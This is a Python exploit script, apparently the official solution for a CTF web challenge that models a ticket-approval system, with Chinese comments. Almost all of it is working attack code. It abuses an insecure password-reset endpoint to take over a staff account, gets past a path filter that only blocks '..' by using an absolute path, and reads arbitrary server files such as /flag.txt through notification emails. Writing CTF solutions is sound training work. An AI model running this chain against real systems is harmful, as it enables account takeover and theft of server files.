#!/usr/bin/env python3
"""《工单审核系统》exp（官方解，仅出题组内部使用）。

链路：
1. 注册申请人账号，拿到自己的站内地址；
2. /reset 里把「要重置的账号」改成值班账号 staff_notify，投递地址仍填自己 → 越权重置票据；
3. 用票据把 staff 的口令改掉并登录；
4. Staff 页「系统设置」里的「邮件正文模板文件」填目标文件的绝对路径（只拦 ..，绝对路径直通）；
5. 切回自己的申请人账号交一张工单，等一轮审批，工单通知的正文就是目标文件内容。

只依赖标准库：

    python exp.py --base-url http://127.0.0.1:8000 --path /flag.txt
"""

from __future__ import annotations

import argparse
import http.cookiejar
import re
import secrets
import string
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

TOKEN_RE = re.compile(r"/reset/([A-Za-z0-9_\-]{16,})")
FLAG_RE = re.compile(r"[A-Za-z0-9_]{2,}\{[^}\s]{4,}\}")
MAIL_BODY_RE = re.compile(r'<pre class="mail-body">(.*?)</pre>', re.S)


class Session:
    """一个独立的浏览器会话（自带 cookie jar）。"""

    def __init__(self, base_url: str) -> None:
        self.base = base_url.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar)
        )

    def get(self, path: str) -> tuple[int, str]:
        return self._request("GET", path)

    def post(self, path: str, data: dict) -> tuple[int, str]:
        return self._request("POST", path, data)

    def _request(self, method: str, path: str, data: dict | None = None) -> tuple[int, str]:
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        request = urllib.request.Request(self.base + path, data=body, method=method)
        try:
            with self.opener.open(request, timeout=15) as response:
                return response.status, response.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")


def log(step: str, message: str) -> None:
    print("[%s] %s" % (step, message), flush=True)


def random_name(prefix: str) -> str:
    alphabet = string.ascii_lowercase + string.digits
    return prefix + "".join(secrets.choice(alphabet) for _ in range(8))


def fail(message: str) -> None:
    print("[x] " + message, file=sys.stderr)
    raise SystemExit(1)


def register(session: Session, username: str, password: str) -> None:
    status, page = session.post(
        "/register",
        {"username": username, "password": password, "confirm_password": password},
    )
    if status != 200 or "该账号或站内地址已被占用" in page:
        fail("注册失败（HTTP %d）" % status)


def login(session: Session, username: str, password: str) -> None:
    status, page = session.post("/login", {"username": username, "password": password})
    if status != 200 or "账号或口令不正确" in page:
        fail("登录 %s 失败（HTTP %d）" % (username, status))


def issue_reset_for_staff(session: Session, mailbox: str) -> str:
    status, page = session.post("/reset", {"account": "staff_notify", "notify_mailbox": mailbox})
    if status != 200 or "已为账号「staff_notify」" not in page:
        fail("越权重置票据失败：请求被拒（HTTP %d）" % status)
    log("2", "已为 staff_notify 签发票据，投递至 %s" % mailbox)

    status, inbox = session.get("/inbox")
    match = TOKEN_RE.search(inbox)
    if not match:
        fail("收件箱里没有找回邮件（HTTP %d）" % status)
    return match.group(1)


def reset_password(session: Session, token: str, password: str) -> None:
    status, page = session.post(
        "/reset/" + token,
        {"password": password, "confirm_password": password},
    )
    if status != 200 or "口令已更新" not in page:
        fail("重置口令失败（HTTP %d）" % status)


def save_source(session: Session, path: str) -> str:
    status, page = session.post(
        "/staff/settings", {"action": "save_settings", "source_path": path}
    )
    if status != 200 or "系统设置已保存" not in page:
        fail("保存模板文件路径失败（HTTP %d）：%s" % (status, first_line(page)))
    status, page = session.get("/staff/settings")
    if "已加载模板文件" not in page:
        fail("模板文件不可读，拿不到文件内容")
    return first_line(re.search(r"已加载模板文件[^<]*", page).group(0))


def submit_ticket(session: Session) -> None:
    status, _ = session.post(
        "/tickets",
        {
            "title": "显示器采购",
            "amount_cents": "4800",
            "equipment_list": "27 寸显示器 x2",
            "public_note": "",
        },
    )
    if status not in (200, 302):
        fail("提交工单失败（HTTP %d）" % status)


def wait_flag(session: Session, deadline: float) -> str:
    while time.time() < deadline:
        _, inbox = session.get("/inbox")
        for body in MAIL_BODY_RE.findall(inbox):
            match = FLAG_RE.search(body.strip())
            if match:
                return match.group(0)
        time.sleep(2)
    return ""


def first_line(text: str) -> str:
    return text.strip().splitlines()[0][:160] if text.strip() else ""


def main() -> int:
    parser = argparse.ArgumentParser(description="《工单审核系统》exp")
    parser.add_argument("--base-url", default="http://127.0.0.1:8000")
    parser.add_argument("--path", default="/flag.txt", help="邮件正文模板文件要读的绝对路径")
    parser.add_argument("--wait", type=int, default=60, help="等待审批发信的最长秒数")
    parser.add_argument("--user", default="", help="申请人账号（默认随机）")
    args = parser.parse_args()

    username = args.user or random_name("player")
    mailbox = "%s@mail.local" % username
    password = secrets.token_urlsafe(12)
    staff_password = secrets.token_urlsafe(12)
    deadline = time.time() + args.wait

    me = Session(args.base_url)
    staff = Session(args.base_url)

    log("1", "注册申请人 %s（%s）" % (username, mailbox))
    register(me, username, password)

    token = issue_reset_for_staff(me, mailbox)
    reset_password(me, token, staff_password)

    log("3", "用票据把 staff_notify 的口令改掉并登录")
    login(staff, "staff_notify", staff_password)
    if "系统设置" not in staff.get("/staff/settings")[1]:
        fail("登录后拿不到系统设置页")

    log("4", "邮件正文模板文件 → %s" % args.path)
    log("4", save_source(staff, args.path))

    log("5", "切回申请人账号 %s 提交工单" % username)
    submit_ticket(me)

    log("6", "等待审批周期（最长 %d 秒）" % args.wait)
    flag = wait_flag(me, deadline)
    if not flag:
        fail("等待超时：收件箱里没有出现 Flag")
    print("\nFLAG: " + flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
